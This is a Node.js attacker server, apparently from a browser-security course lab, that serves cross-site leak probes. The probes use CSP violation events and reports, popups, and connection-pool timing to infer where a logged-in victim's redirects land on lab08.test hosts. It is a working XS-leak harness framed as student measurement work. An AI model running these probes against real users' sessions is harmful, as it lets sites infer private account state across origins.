const http = require("http");

const PORT = Number(process.env.PORT || 3000);
const TARGETS = {
  guest: "http://guest.lab08.test:8080",
  user: "http://user.lab08.test:8080",
  admin: "http://admin.lab08.test:8080",
  landing: "http://landing.lab08.test:8080"
};
const HTTPS_TARGETS = {
  guest: "https://guest.lab08.test",
  user: "https://user.lab08.test",
  admin: "https://admin.lab08.test",
  landing: "https://landing.lab08.test"
};
const LOCAL_TARGETS = {
  guest: "http://127.0.0.1:5208",
  user: "http://127.0.0.1:5308",
  admin: "http://127.0.0.1:5408",
  landing: "http://127.0.0.1:5508"
};
const PROBES = [
  { probeId: "probe-a", allow: "guest" },
  { probeId: "probe-b", allow: "user" },
  { probeId: "probe-c", allow: "admin" },
  { probeId: "probe-d", allow: "landing" }
];
const PROBE_BY_ID = new Map(PROBES.map((probe) => [probe.probeId, probe]));

const reportStore = new Map();
const MAX_REPORT_ENTRIES = 10000;
const MAX_REPORTS_PER_KEY = 200;

function storeReport(requestId, probeId, reportJson) {
  const key = `${requestId}::${probeId}`;
  if (!reportStore.has(key)) {
    reportStore.set(key, []);
  }
  const bucket = reportStore.get(key);
  bucket.push({ receivedAt: Date.now(), report: reportJson });
  if (bucket.length > MAX_REPORTS_PER_KEY) {
    bucket.splice(0, bucket.length - MAX_REPORTS_PER_KEY);
  }
  while (reportStore.size > MAX_REPORT_ENTRIES) {
    const oldest = reportStore.keys().next().value;
    reportStore.delete(oldest);
  }
}

function getReports(requestId, probeId) {
  const key = `${requestId}::${probeId}`;
  return (reportStore.get(key) || []).map((entry) => entry.report);
}

function html(body, extraHeaders = {}) {
  return {
    status: 200,
    headers: {
      "Content-Type": "text/html; charset=utf-8",
      "Cache-Control": "no-store",
      "X-Content-Type-Options": "nosniff",
      ...extraHeaders
    },
    body
  };
}

function probeScript() {
  return `
    async function wait(ms) {
      return new Promise((resolve) => setTimeout(resolve, ms));
    }

    window.runCspProbe = async function runCspProbe(victimUrl) {
      const startedAt = performance.now();
      const violations = [];
      const handler = (event) => {
        violations.push({
          blockedURI: event.blockedURI,
          effectiveDirective: event.effectiveDirective,
          violatedDirective: event.violatedDirective,
          disposition: event.disposition,
          originalPolicy: event.originalPolicy,
          elapsedMs: performance.now() - startedAt
        });
      };
      document.addEventListener("securitypolicyviolation", handler);
      let fetchOutcome = "pending";
      let errorName = null;
      try {
        await fetch(victimUrl, {
          mode: "no-cors",
          credentials: "include",
          cache: "no-store",
          redirect: "follow"
        });
        fetchOutcome = "resolved";
      } catch (error) {
        fetchOutcome = "rejected";
        errorName = error && error.name ? error.name : String(error);
      }
      await wait(75);
      document.removeEventListener("securitypolicyviolation", handler);
      return {
        surface: "csp-fetch-connect-src",
        directive: "connect-src",
        browserAction: "fetch no-cors with redirect follow",
        fetchOutcome,
        errorName,
        violations,
        elapsedMs: performance.now() - startedAt
      };
    };

    window.runResourceProbe = async function runResourceProbe(victimUrl) {
      const startedAt = performance.now();
      return new Promise((resolve) => {
        const img = new Image();
        let settled = false;
        const finish = (eventName) => {
          if (settled) return;
          settled = true;
          img.remove();
          resolve({
            surface: "resource-image-event",
            browserAction: "Image() load through redirect",
            eventName,
            elapsedMs: performance.now() - startedAt
          });
        };
        img.onload = () => finish("load");
        img.onerror = () => finish("error");
        img.referrerPolicy = "no-referrer";
        img.src = victimUrl;
        document.body.appendChild(img);
        setTimeout(() => finish("timeout"), 2500);
      });
    };

    window.runPopupProbe = async function runPopupProbe(victimUrl) {
      const startedAt = performance.now();
      const popup = window.open(victimUrl, "_blank", "noopener=false,width=360,height=240");
      await wait(500);
      let closed = null;
      let openerReadable = null;
      let locationReadable = null;
      let locationError = null;
      try {
        closed = popup ? popup.closed : null;
      } catch (error) {
        closed = "error";
      }
      try {
        openerReadable = popup ? popup.opener === window : null;
      } catch (error) {
        openerReadable = "error";
      }
      try {
        locationReadable = popup ? String(popup.location.href) : null;
      } catch (error) {
        locationReadable = false;
        locationError = error && error.name ? error.name : String(error);
      }
      try {
        if (popup && !popup.closed) popup.close();
      } catch (error) {
        // Closing a cross-origin popup may fail in some browsers; ignore for measurement.
      }
      return {
        surface: "navigation-popup-window",
        browserAction: "window.open to victim redirect endpoint",
        closed,
        openerReadable,
        locationReadable,
        locationError,
        elapsedMs: performance.now() - startedAt
      };
    };
  `;
}

function cp2Page() {
  const probesJson = JSON.stringify(PROBES.map((probe) => ({ probeId: probe.probeId })));
  return html(`<!doctype html>
    <html>
      <head>
        <meta charset="utf-8">
        <title>Lab08 CP2 Student Attacker</title>
        <style>
          body { font-family: system-ui, sans-serif; max-width: 980px; margin: 32px auto; line-height: 1.5; }
          button, input { font: inherit; padding: 6px 10px; }
          table { border-collapse: collapse; width: 100%; margin-top: 16px; }
          th, td { border: 1px solid #ddd; padding: 6px 8px; text-align: left; vertical-align: top; }
          code, pre { background: #f4f4f4; border-radius: 4px; padding: 2px 4px; }
          pre { overflow: auto; padding: 12px; }
          .panel { border: 1px solid #ddd; border-radius: 6px; padding: 16px; margin: 16px 0; }
          .muted { color: #555; }
        </style>
      </head>
      <body>
        <h1>Lab08 CP2 Student Attacker</h1>
        <div class="panel">
          <label for="samples">Samples</label>
          <input id="samples" type="number" min="1" max="50" value="10">
          <button id="run" type="button">Run navigation measurements</button>
          <button id="copy-json" type="button">Copy raw JSON</button>
          <button id="download-json" type="button">Download raw JSON</button>
          <p class="muted">Sign in on the victim site inside Docker Chrome first. This page opens top-level popup probes and records raw browser-visible navigation policy behavior only.</p>
        </div>
        <div class="panel">
          <h2>Raw Observations Only</h2>
          <table>
            <thead>
              <tr>
                <th>Sample</th>
                <th>Probe ID</th>
                <th>CSP event</th>
                <th>Navigation outcome</th>
                <th>Popup opened</th>
                <th>Event count</th>
                <th>Report count</th>
                <th>Elapsed ms</th>
                <th>Violation count</th>
                <th>Blocked URI</th>
                <th>Raw note</th>
              </tr>
            </thead>
            <tbody id="rows"></tbody>
          </table>
          <pre id="raw-json">[]</pre>
        </div>
        <div class="panel">
          <h2>Validation / not attacker-visible</h2>
          <p>Ground truth must be checked separately after the experiment. This page does not read observer logs, server logs, debug events, HAR, proxy logs, DevTools Protocol, or Playwright network data.</p>
        </div>
        <script>
          const PROBES = ${probesJson};
          const victimUrl = "https://victim.lab08.test/";
          let latestRows = [];

          function runSingleProbe(probeId, rid) {
            const startedAt = performance.now();
            return new Promise((resolve) => {
              const popupUrl = "/probe-nav.html?probe=" + encodeURIComponent(probeId)
                + "&rid=" + encodeURIComponent(rid)
                + "&victim=" + encodeURIComponent(victimUrl + "?rid=" + encodeURIComponent(rid));
              const popup = window.open(popupUrl, "lab08-" + rid, "popup,width=420,height=320");
              const popupOpened = popup !== null;
              let eventCount = 0;
              let lastReportCount = 0;
              let lastReports = [];
              let settled = false;
              const finish = (message) => {
                if (settled) return;
                settled = true;
                window.removeEventListener("message", onMessage);
                try {
                  if (popup && !popup.closed) popup.close();
                } catch (error) {
                  // Cross-origin popup close failures are recorded as raw browser behavior only.
                }
                const violations = Array.isArray(message.violations) ? message.violations : [];
                const reports = Array.isArray(message.reports) ? message.reports : lastReports;
                const reportCount = Number(message.reportCount || lastReportCount || reports.length || 0);
                const navigationStatus = message.navigationOutcome === "timeout-or-navigated"
                  ? "timeout"
                  : message.navigationOutcome;
                const elapsedMs = performance.now() - startedAt;
                resolve({
                  surface: "csp-form-action-top-level-navigation",
                  browserAction: "popup top-level GET form navigation",
                  popupOpened,
                  eventCount,
                  reportCount,
                  navigationOutcome: navigationStatus,
                  cspEventStatus: violations.length > 0 ? "present" : "missing",
                  navigation: {
                    status: navigationStatus,
                    popupOpened
                  },
                  cspEvent: {
                    status: violations.length > 0 ? "present" : "missing",
                    count: violations.length,
                    violations
                  },
                  cspReport: {
                    status: reportCount > 0 ? "present" : "missing",
                    count: reportCount,
                    reports
                  },
                  timing: {
                    elapsedMs
                  },
                  violations,
                  reports,
                  elapsedMs
                });
              };
              const onMessage = (event) => {
                if (event.origin !== location.origin) return;
                if (!event.data || event.data.requestId !== rid) return;
                eventCount += 1;
                finish(event.data);
              };
              window.addEventListener("message", onMessage);
              if (!popupOpened) {
                finish({
                  requestId: rid,
                  navigationOutcome: "popup-blocked",
                  eventCount: 0,
                  reportCount: 0,
                  violations: []
                });
                return;
              }
              setTimeout(async () => {
                if (settled) return;
                try {
                  const poll = await fetch("/csp-report?rid=" + encodeURIComponent(rid)
                    + "&probe=" + encodeURIComponent(probeId));
                  const data = await poll.json();
                  lastReports = Array.isArray(data.reports) ? data.reports : [];
                  lastReportCount = Number(data.reportCount || lastReports.length || 0);
                } catch (error) {
                  // Poll failure is itself a raw observation.
                }
                finish({
                  requestId: rid,
                  navigationOutcome: lastReportCount > 0 ? "csp-report-received" : "timeout-or-navigated",
                  eventCount,
                  reportCount: lastReportCount,
                  reports: lastReports,
                  violations: []
                });
              }, 2500);
            });
          }
          window.runSingleNavigationProbe = runSingleProbe;

          function render(rows) {
            latestRows = rows;
            const tbody = document.getElementById("rows");
            tbody.textContent = "";
            for (const row of rows) {
              const tr = document.createElement("tr");
              const violations = row.cspEvent && Array.isArray(row.cspEvent.violations)
                ? row.cspEvent.violations
                : (Array.isArray(row.signal.violations) ? row.signal.violations : []);
              const reports = row.cspReport && Array.isArray(row.cspReport.reports)
                ? row.cspReport.reports
                : (Array.isArray(row.signal.reports) ? row.signal.reports : []);
              const blockedFromEvents = violations.map((violation) => violation.blockedURI || "");
              const blockedFromReports = reports.map((report) => report["blocked-uri"] || report.blockedURI || "");
              const blocked = blockedFromEvents.concat(blockedFromReports).filter(Boolean).join(", ");
              for (const value of [
                row.sampleId,
                row.probeId,
                row.cspEvent ? row.cspEvent.status : row.cspEventStatus,
                row.navigation ? row.navigation.status : row.signal.navigationOutcome,
                String(Boolean(row.navigation ? row.navigation.popupOpened : row.signal.popupOpened)),
                row.cspEvent ? row.cspEvent.count : row.signal.eventCount,
                row.cspReport ? row.cspReport.count : row.signal.reportCount,
                Math.round(Number(row.timing ? row.timing.elapsedMs : row.signal.elapsedMs || 0)),
                violations.length + reports.length,
                blocked,
                row.rawNote
              ]) {
                const td = document.createElement("td");
                td.textContent = String(value);
                tr.appendChild(td);
              }
              tbody.appendChild(tr);
            }
            document.getElementById("raw-json").textContent = JSON.stringify(rows, null, 2);
          }

          document.getElementById("run").addEventListener("click", async () => {
            const count = Math.max(1, Math.min(50, Number(document.getElementById("samples").value) || 10));
            const rows = [];
            document.getElementById("run").disabled = true;
            try {
              for (let sample = 0; sample < count; sample += 1) {
                for (const probe of PROBES) {
                  const sampleId = "sample-" + String(sample + 1).padStart(3, "0");
                  const rid = "cp2-nav-" + sampleId + "-" + probe.probeId + "-" + Date.now();
                  const signal = await runSingleProbe(probe.probeId, rid);
                  rows.push({
                    schemaVersion: "lab08.cp2.navigation-raw.v2",
                    sampleId,
                    probeId: probe.probeId,
                    requestId: rid,
                    cspEventStatus: signal.cspEventStatus,
                    navigation: signal.navigation,
                    cspEvent: signal.cspEvent,
                    cspReport: signal.cspReport,
                    timing: signal.timing,
                    rawNote: "raw browser-observed top-level navigation row; no inference or filtering applied",
                    signal
                  });
                  render(rows);
                }
              }
            } finally {
              document.getElementById("run").disabled = false;
            }
          });

          document.getElementById("copy-json").addEventListener("click", async () => {
            await navigator.clipboard.writeText(JSON.stringify(latestRows, null, 2));
          });

          document.getElementById("download-json").addEventListener("click", () => {
            const blob = new Blob([JSON.stringify(latestRows, null, 2) + "\\n"], { type: "application/json" });
            const link = document.createElement("a");
            link.href = URL.createObjectURL(blob);
            link.download = "lab08-cp2-navigation-raw-observations.json";
            link.click();
            URL.revokeObjectURL(link.href);
          });
        </script>
      </body>
    </html>`);
}

function cp2ReferencePage() {
  const probesJson = JSON.stringify(PROBES.map((probe) => ({ probeId: probe.probeId })));
  return html(`<!doctype html>
    <html>
      <head>
        <meta charset="utf-8">
        <title>Lab08 CP2 Attacker</title>
        <style>
          body { font-family: system-ui, sans-serif; max-width: 980px; margin: 32px auto; line-height: 1.5; }
          button, input { font: inherit; padding: 6px 10px; }
          table { border-collapse: collapse; width: 100%; margin-top: 16px; }
          th, td { border: 1px solid #ddd; padding: 6px 8px; text-align: left; vertical-align: top; }
          code, pre { background: #f4f4f4; border-radius: 4px; padding: 2px 4px; }
          pre { overflow: auto; padding: 12px; }
          .panel { border: 1px solid #ddd; border-radius: 6px; padding: 16px; margin: 16px 0; }
          .muted { color: #555; }
        </style>
      </head>
      <body>
        <h1>Lab08 CP2 Reference Attacker</h1>
        <div class="panel">
          <label for="samples">Samples</label>
          <input id="samples" type="number" min="1" max="50" value="10">
          <button id="run" type="button">Run fetch comparison</button>
          <button id="copy-json" type="button">Copy raw JSON</button>
          <button id="download-json" type="button">Download raw JSON</button>
          <p class="muted">This reference page preserves the older fetch/connect-src comparison mode. It is not the primary CP2 oracle for the SameSite=Lax workflow.</p>
        </div>
        <div class="panel">
          <h2>Raw Observations Only</h2>
          <table>
            <thead>
              <tr>
                <th>Sample</th>
                <th>Probe ID</th>
                <th>CSP event</th>
                <th>Fetch</th>
                <th>Elapsed ms</th>
                <th>Blocked URI count</th>
                <th>Blocked URI</th>
                <th>Raw note</th>
              </tr>
            </thead>
            <tbody id="rows"></tbody>
          </table>
          <pre id="raw-json">[]</pre>
        </div>
        <div class="panel">
          <h2>Validation / not attacker-visible</h2>
          <p>Ground truth must be checked separately after the experiment. This page does not read observer logs, server logs, debug events, HAR, proxy logs, or Playwright network data.</p>
        </div>
        <script>
          const PROBES = ${probesJson};
          const victimUrl = location.protocol === "https:"
            ? "https://victim.lab08.test/"
            : "http://victim.lab08.test:8080/";
          let latestRows = [];

          function cspEventStatus(signal) {
            const violations = Array.isArray(signal.violations) ? signal.violations : [];
            return violations.length > 0 ? "present" : "missing";
          }

          async function runSingleProbe(probeId, rid) {
            const frame = document.createElement("iframe");
            frame.hidden = true;
            frame.src = "/probe-csp.html?probe=" + encodeURIComponent(probeId);
            document.body.appendChild(frame);
            await new Promise((resolve, reject) => {
              frame.onload = resolve;
              frame.onerror = reject;
              setTimeout(() => reject(new Error("probe frame timeout")), 3000);
            });
            const signal = await frame.contentWindow.runCspProbe(victimUrl + "?rid=" + encodeURIComponent(rid));
            frame.remove();
            return signal;
          }

          function render(rows) {
            latestRows = rows;
            const tbody = document.getElementById("rows");
            tbody.textContent = "";
            for (const row of rows) {
              const tr = document.createElement("tr");
              const violations = Array.isArray(row.signal.violations) ? row.signal.violations : [];
              const blocked = violations.map((violation) => violation.blockedURI || "").join(", ");
              for (const value of [
                row.sampleId,
                row.probeId,
                row.cspEventStatus,
                row.signal.fetchOutcome,
                Math.round(Number(row.signal.elapsedMs || 0)),
                violations.length,
                blocked,
                row.rawNote
              ]) {
                const td = document.createElement("td");
                td.textContent = String(value);
                tr.appendChild(td);
              }
              tbody.appendChild(tr);
            }
            document.getElementById("raw-json").textContent = JSON.stringify(rows, null, 2);
          }

          document.getElementById("run").addEventListener("click", async () => {
            const count = Math.max(1, Math.min(50, Number(document.getElementById("samples").value) || 10));
            const rows = [];
            document.getElementById("run").disabled = true;
            try {
              for (let sample = 0; sample < count; sample += 1) {
                for (const probe of PROBES) {
                  const sampleId = "sample-" + String(sample + 1).padStart(3, "0");
                  const rid = "cp2-" + sampleId + "-" + probe.probeId + "-" + Date.now();
                  const signal = await runSingleProbe(probe.probeId, rid);
                  rows.push({
                    sampleId,
                    probeId: probe.probeId,
                    requestId: rid,
                    cspEventStatus: cspEventStatus(signal),
                    rawNote: "raw browser-observed row; no inference or filtering applied",
                    signal
                  });
                  render(rows);
                }
              }
            } finally {
              document.getElementById("run").disabled = false;
            }
          });

          document.getElementById("copy-json").addEventListener("click", async () => {
            await navigator.clipboard.writeText(JSON.stringify(latestRows, null, 2));
          });

          document.getElementById("download-json").addEventListener("click", () => {
            const blob = new Blob([JSON.stringify(latestRows, null, 2) + "\\n"], { type: "application/json" });
            const link = document.createElement("a");
            link.href = URL.createObjectURL(blob);
            link.download = "lab08-cp2-raw-observations.json";
            link.click();
            URL.revokeObjectURL(link.href);
          });
        </script>
      </body>
    </html>`);
}

function poolCalibrationPage() {
  return html(`<!doctype html>
    <html>
      <head><meta charset="utf-8"><title>Lab08 Pool Calibration</title></head>
      <body>
        <h1>Lab08 CP2a Pool Calibration</h1>
        <p>This calibration page allocates attacker-owned long-lived requests and measures an attacker-owned iframe navigation. It does not contact the victim or observer.</p>
        <script>
          function wait(ms) {
            return new Promise((resolve) => setTimeout(resolve, ms));
          }

          function blockerHost(index) {
            return "s" + String(index).padStart(3, "0") + ".pool.attacker.test";
          }

          window.runPoolCapacityTrial = async function runPoolCapacityTrial(options) {
            const trialId = String(options.trialId);
            const blockerCount = Number(options.blockerCount);
            const controlledSlot = Boolean(options.controlledSlot);
            const warmupMs = Number(options.warmupMs || 300);
            const stallWindowMs = Number(options.stallWindowMs || 350);
            const nonce = encodeURIComponent(trialId + "-" + Date.now());
            const controllers = [];
            const checkpoint = async (stage) => {
              if (typeof window.poolCalibrationCheckpoint === "function") {
                await window.poolCalibrationCheckpoint({
                  trialId,
                  stage,
                  attemptedHolds: controllers.length
                });
              }
            };
            const startHold = (host, label) => {
              const controller = new AbortController();
              controllers.push(controller);
              fetch("https://" + host + "/hold?trial=" + encodeURIComponent(trialId)
                + "&nonce=" + nonce + "-" + label, {
                mode: "no-cors",
                cache: "no-store",
                signal: controller.signal
              }).catch(() => {});
            };

            for (let index = 0; index < blockerCount; index += 1) {
              startHold(blockerHost(index), "blocker-" + index);
            }
            if (controlledSlot) startHold("controlled.pool.attacker.test", "controlled-slot");
            await wait(warmupMs);
            await checkpoint("allocation-ready");

            const startedAt = performance.now();
            let settled = false;
            let outcome = "pending";
            const frame = document.createElement("iframe");
            frame.hidden = true;
            const completion = new Promise((resolve) => {
              frame.onload = () => {
                settled = true;
                outcome = "load";
                resolve();
              };
              frame.onerror = () => {
                settled = true;
                outcome = "error";
                resolve();
              };
            });
            frame.src = "https://ajj.pool.attacker.test/separator?trial=" + encodeURIComponent(trialId) + "&nonce=" + nonce;
            document.body.appendChild(frame);
            await wait(stallWindowMs);
            const stalledBeforeRelease = !settled;
            await checkpoint("pre-release");
            for (const controller of controllers) controller.abort();
            await Promise.race([completion, wait(5000).then(() => { outcome = "timeout"; })]);
            frame.remove();
            await wait(25);
            await checkpoint("post-cleanup");
            return {
              surface: "attacker-owned-iframe-separator-timing",
              trialId,
              blockerCount,
              controlledSlot,
              attemptedHolds: controllers.length,
              stallWindowMs,
              stalledBeforeRelease,
              separatorOutcome: outcome,
              separatorElapsedMs: performance.now() - startedAt
            };
          };
        </script>
      </body>
    </html>`);
}

function handle(req, res) {
  const url = new URL(req.url, "http://attacker.lab08.test");

  if (url.pathname === "/health") {
    res.writeHead(200, {
      "Content-Type": "application/json; charset=utf-8",
      "Cache-Control": "no-store"
    });
    res.end(JSON.stringify({ ok: true, service: "attacker" }));
    return;
  }

  if (url.pathname === "/" || url.pathname === "/cp2") {
    const page = cp2Page();
    res.writeHead(page.status, page.headers);
    res.end(page.body);
    return;
  }

  if (url.pathname === "/cp2-reference") {
    const page = cp2ReferencePage();
    res.writeHead(page.status, page.headers);
    res.end(page.body);
    return;
  }

  if (url.pathname === "/pool-calibration") {
    const page = poolCalibrationPage();
    res.writeHead(page.status, page.headers);
    res.end(page.body);
    return;
  }

  if (url.pathname === "/csp-report" && req.method === "POST") {
    let body = "";
    req.on("data", (chunk) => { body += chunk; });
    req.on("end", () => {
      let reportJson = null;
      try { reportJson = JSON.parse(body); } catch (e) { /* ignore */ }
      const requestId = url.searchParams.get("rid") || "missing-rid";
      const probeId = url.searchParams.get("probe") || "missing-probe";
      const reports = Array.isArray(reportJson) ? reportJson : [reportJson];
      for (const report of reports) {
        if (!report) continue;
        const normalizedReport = report["csp-report"] || report.body || report;
        storeReport(requestId, probeId, normalizedReport);
      }
      res.writeHead(204, {
        "Cache-Control": "no-store"
      });
      res.end();
    });
    return;
  }

  if (url.pathname === "/csp-report" && req.method === "GET") {
    const requestId = url.searchParams.get("rid") || "missing-rid";
    const probeId = url.searchParams.get("probe") || "missing-probe";
    const reports = getReports(requestId, probeId);
    res.writeHead(200, {
      "Content-Type": "application/json; charset=utf-8",
      "Cache-Control": "no-store"
    });
    res.end(JSON.stringify({ requestId, probeId, reportCount: reports.length, reports }));
    return;
  }

  if (url.pathname === "/probe-nav.html") {
    const requestedProbeId = url.searchParams.get("probe") || "probe-d";
    const probe = PROBE_BY_ID.get(requestedProbeId) || PROBE_BY_ID.get("probe-d");
    const allow = probe.allow;
    const allowedTarget = HTTPS_TARGETS[allow] || HTTPS_TARGETS.landing;
    const requestId = url.searchParams.get("rid") || "missing-rid";
    const victimUrl = url.searchParams.get("victim") || "https://victim.lab08.test/";
    const reportUri = `/csp-report?rid=${encodeURIComponent(requestId)}&probe=${encodeURIComponent(requestedProbeId)}`;
    const policy = [
      "default-src 'self'",
      "script-src 'unsafe-inline'",
      `form-action https://victim.lab08.test ${allowedTarget}`,
      `report-uri ${reportUri}`,
      "base-uri 'none'"
    ].join("; ");
    const page = html(`<!doctype html>
      <html>
        <head><meta charset="utf-8"><title>Lab08 Navigation Probe</title></head>
        <body>
          <form id="probe-form" method="get" action="${victimUrl.replaceAll("&", "&amp;").replaceAll('"', "&quot;")}"></form>
          <script>
            const requestId = ${JSON.stringify(requestId)};
            const violations = [];
            const startedAt = performance.now();
            document.addEventListener("securitypolicyviolation", (event) => {
              violations.push({
                blockedURI: event.blockedURI,
                effectiveDirective: event.effectiveDirective,
                violatedDirective: event.violatedDirective,
                disposition: event.disposition,
                originalPolicy: event.originalPolicy,
                elapsedMs: performance.now() - startedAt
              });
              if (window.opener) {
                window.opener.postMessage({
                  requestId,
                  navigationOutcome: "csp-violation-before-navigation",
                  violations
                }, location.origin);
              }
            });
            window.addEventListener("load", () => {
              setTimeout(() => document.getElementById("probe-form").submit(), 25);
            });
          </script>
        </body>
      </html>`, {
      "Content-Security-Policy": policy
    });
    res.writeHead(page.status, page.headers);
    res.end(page.body);
    return;
  }

  if (url.pathname === "/probe-csp.html") {
    const allowParam = url.searchParams.get("allow");
    const requestedProbeId = url.searchParams.get("probe")
      || (allowParam ? (PROBES.find((candidate) => candidate.allow === allowParam) || {}).probeId : null)
      || "probe-d";
    const probe = PROBE_BY_ID.get(requestedProbeId) || PROBE_BY_ID.get("probe-d");
    const allow = probe.allow;
    const allowedTargets = [
      TARGETS[allow] || TARGETS.landing,
      HTTPS_TARGETS[allow] || HTTPS_TARGETS.landing,
      LOCAL_TARGETS[allow] || LOCAL_TARGETS.landing
    ].join(" ");
    const targetSources = [
      ...Object.values(TARGETS),
      ...Object.values(HTTPS_TARGETS),
      ...Object.values(LOCAL_TARGETS)
    ].join(" ");
    const policy = [
      "default-src 'self'",
      `connect-src 'self' https://victim.lab08.test http://victim.lab08.test:8080 ${allowedTargets}`,
      `img-src 'self' https://victim.lab08.test http://victim.lab08.test:8080 ${targetSources}`,
      "script-src 'unsafe-inline'",
      "base-uri 'none'",
      "form-action 'self'"
    ].join("; ");
    const page = html(`<!doctype html>
      <html>
        <head><meta charset="utf-8"><title>Lab08 CSP Probe</title></head>
        <body>
          <h1>Lab08 CSP Probe</h1>
          <script>${probeScript()}</script>
        </body>
      </html>`, {
      "Content-Security-Policy": policy
    });
    res.writeHead(page.status, page.headers);
    res.end(page.body);
    return;
  }

  if (url.pathname === "/probe.html") {
    const page = html(`<!doctype html>
      <html>
        <head><meta charset="utf-8"><title>Lab08 Probe</title></head>
        <body>
          <h1>Lab08 Probe</h1>
          <script>${probeScript()}</script>
        </body>
      </html>`);
    res.writeHead(page.status, page.headers);
    res.end(page.body);
    return;
  }

  res.writeHead(404, {
    "Content-Type": "text/plain; charset=utf-8",
    "Cache-Control": "no-store"
  });
  res.end("not found\n");
}

function createServer() {
  return http.createServer(handle);
}

if (require.main === module) {
  createServer().listen(PORT, () => {
    console.log(`lab08 attacker listening on ${PORT}`);
  });
}

module.exports = {
  createServer,
  handle,
  PROBES
};
